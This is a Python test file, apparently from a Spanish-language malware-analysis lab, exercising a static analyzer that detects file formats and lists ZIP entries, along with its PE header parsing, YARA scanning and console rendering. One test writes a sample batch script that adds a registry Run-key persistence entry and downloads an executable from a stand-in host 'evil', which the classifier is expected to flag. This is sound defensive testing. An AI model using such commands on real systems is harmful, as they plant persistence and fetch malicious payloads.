from __future__ import annotations

import sys
import zipfile
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "scripts" / "dynamic"))

import static_analysis as stan  # noqa: E402


def test_detect_format_magic_and_extension(tmp_path):
    pe = tmp_path / "x.bin"
    pe.write_bytes(b"MZ" + b"\x00" * 100)
    assert stan.detect_format(pe, pe.read_bytes()) == "PE"
    z = tmp_path / "z.zip"
    with zipfile.ZipFile(z, "w") as archive:
        archive.writestr("a.txt", "hola")
    assert stan.detect_format(z, z.read_bytes()) == "ZIP"
    bat = tmp_path / "b.bat"
    bat.write_bytes(b"@echo off\r\n")
    assert stan.detect_format(bat, bat.read_bytes()) == "BAT"


def test_zip_analysis_lists_entries(tmp_path):
    z = tmp_path / "muestra.zip"
    with zipfile.ZipFile(z, "w") as archive:
        archive.writestr("payload.exe", b"MZ fake")
        archive.writestr("leame.txt", "texto")
    result = stan.analyze_file(z)
    assert result["available"] and result["format"] == "ZIP"
    assert result["count"] == 2
    names = {e["name"] for e in result["entries"]}
    assert names == {"payload.exe", "leame.txt"}


def test_script_classifier_flags(tmp_path):
    bat = tmp_path / "evil.bat"
    bat.write_text("@echo off\nreg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d y\ncurl http://evil/x.exe -o x.exe\n", encoding="utf-8")
    result = stan.analyze_file(bat)
    flags = {f["name"] for f in result["script"]["flags"]}
    assert "persistencia" in flags
    assert "descarga" in flags
    benign = tmp_path / "notas.txt"
    benign.write_text("esto es solo texto sin capacidades\n", encoding="utf-8")
    result2 = stan.analyze_file(benign)
    assert result2["script"]["flags"] == []


def test_pe_analysis_real_artifact():
    import json
    reg = json.load(open(ROOT / "derived" / "lab" / "console" / "registry.json", encoding="utf-8"))
    artifact = next((a for a in reg["artifacts"] if (ROOT / a["path"]).exists() and a["type"] == "PE"), None)
    assert artifact, "sin PE local para test"
    result = stan.analyze_file(ROOT / artifact["path"])
    assert result["available"] and result["format"] == "PE"
    header = result["header"]
    assert header["machine"] in {"x86", "x64", "ARM", "ARM64"}
    assert header["sections_count"] >= 1
    assert result["sections"]
    assert all("entropy" in s for s in result["sections"])
    assert "warnings" in result and "yara" in result


def test_yara_scan_matches_reference_evidence():
    # control positivo: la propia regla TREZ referencia este archivo de evidencia
    ref = ROOT / "derived" / "lab" / "systemsp-neutralized" / "embedded_batch_full.txt"
    assert ref.exists(), "evidencia de referencia ausente"
    hits = stan.yara_scan(ref)
    rules = {h["rule"] for h in hits}
    assert "TREZ_SystemSP_EmbeddedBatch" in rules
    # los campos devueltos son los que consume la UI
    hit = next(h for h in hits if h["rule"] == "TREZ_SystemSP_EmbeddedBatch")
    assert hit["namespace"] and isinstance(hit["tags"], list)


def test_unavailable_or_huge_files(tmp_path):
    missing = stan.analyze_file(tmp_path / "nope.exe")
    assert missing["available"] is False
    big = tmp_path / "big.bin"
    big.write_bytes(b"\x00" * 1024)
    result = stan.analyze_file(big, max_bytes=100)
    assert result["available"] is False and "grande" in result["reason"]


def test_estatico_tab_renders_deep_analysis():
    import json
    import lab_console as console
    reg = json.load(open(ROOT / "derived" / "lab" / "console" / "registry.json", encoding="utf-8"))
    artifact = next((a for a in reg["artifacts"] if (ROOT / a["path"]).exists() and a["type"] == "PE"), None)
    client = console.app.test_client()
    response = client.get(f"/artefacto/{artifact['sha256']}?tab=estatico")
    assert response.status_code == 200
    assert "Análisis estático profundo".encode("utf-8") in response.data
    assert b"Cabecera PE" in response.data
